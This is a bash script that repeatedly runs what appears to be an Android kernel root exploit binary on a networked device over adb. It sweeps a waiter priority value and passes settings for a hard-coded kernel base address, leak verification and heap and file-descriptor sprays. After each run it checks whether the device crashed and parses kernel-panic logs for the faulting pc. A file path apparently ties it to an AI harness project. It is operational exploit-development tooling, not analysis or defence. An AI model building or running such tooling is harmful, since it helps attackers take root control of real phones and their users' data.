#!/bin/bash
# 扫 waiter->prio ∈ {100,110,120,130,139}，判据：崩溃 pc 偏移是否随 prio 变化
ADB="adb -s 192.168.31.142:5555"; BIN=${BIN:-/data/deepseek_harness_projects/dsh-go-repos/tmp/root/bin/glf.p45}
BASE="G12_TEXT_BASE=0xffffff8008080000 G12_LEAK_VERIFY=1 G12_W_TIMEOUT_MS=3000 G12_W_TIMEOUT_ABS=1 G12_RQ_DELAY_MS=50 G12_CLEAN_PS=1 G12_PS_NFDS=320 G12_PS_MARK=1 G12_MC_TASKREL=0x800 G12_T2_DELAY=500 G12_TRIG_N=1 G12_PARK_FOREVER=1 G12_NO_EXIT=1 G12_SPRAY_LOOP=3 G12_MARK_SD=1"
up(){ for i in $(seq 1 80); do timeout 8 $ADB connect 192.168.31.142:5555 >/dev/null 2>&1
  U=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r'); [ -n "$U" ] && [ "$U" -gt 15 ] 2>/dev/null && { echo "$U"; return 0; }; sleep 10; done; return 1; }
one(){
  local P=$1
  local U0; U0=$(up) || { echo "P=$P NO_DEVICE"; return; }
  timeout 30 $ADB shell 'rm -f /sdcard/gl_marks.txt' >/dev/null 2>&1
  timeout 90 $ADB push "$BIN" /data/local/tmp/glfZ >/dev/null 2>&1
  local M0; M0=$(timeout 20 $ADB shell 'md5sum /data/local/tmp/glfZ'|cut -d' ' -f1|tr -d '\r')
  local KP0; KP0=$(timeout 20 $ADB shell 'ls -t /data/log/dumpstate_lastkmsg_*_KP.log.gz 2>/dev/null|head -1' 2>/dev/null|tr -d '\r')
  echo "--- P=$P md5=$M0"
  timeout 90 $ADB shell "cd /data/local/tmp && $BASE G12_PS_PRIO=$P timeout 30 ./glfZ root" >/dev/null 2>&1
  sleep 3
  local U1; U1=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r')
  local V="CRASH"; [ -n "$U1" ] && [ "$U1" -gt "$U0" ] 2>/dev/null && V="ALIVE"
  echo "    verdict=$V"
  local P1; P1=$(up) >/dev/null 2>&1
  local KP; KP=$(timeout 20 $ADB shell 'ls -t /data/log/dumpstate_lastkmsg_*_KP.log.gz 2>/dev/null|head -1' 2>/dev/null|tr -d '\r')
  if [ -n "$KP" ] && [ "$KP" != "$KP0" ]; then
    timeout 120 $ADB pull "$KP" /tmp/kp_$P.gz >/dev/null 2>&1
    python3 - "$P" <<'PY'
import zipfile,sys,re
p=sys.argv[1]
try:
    z=zipfile.ZipFile("/tmp/kp_%s.gz"%p); t=max((z.read(x) for x in z.namelist()),key=len).decode('utf-8','replace')
    m=re.search(r"pc : (\S+)", t); b=re.search(r"BUG at (\S+?)!?", t)
    print("    pc=%s | %s"%(m.group(1) if m else "?", b.group(1) if b else "-"))
except Exception as e: print("    kp read fail", e)
PY
  else
    echo "    kp: (no new KP)"
  fi
}
echo "=== prio sweep start $(date +%H:%M:%S) ==="
for P in 100 110 120 130 139; do one $P; done
echo "=== sweep done $(date +%H:%M:%S) ==="
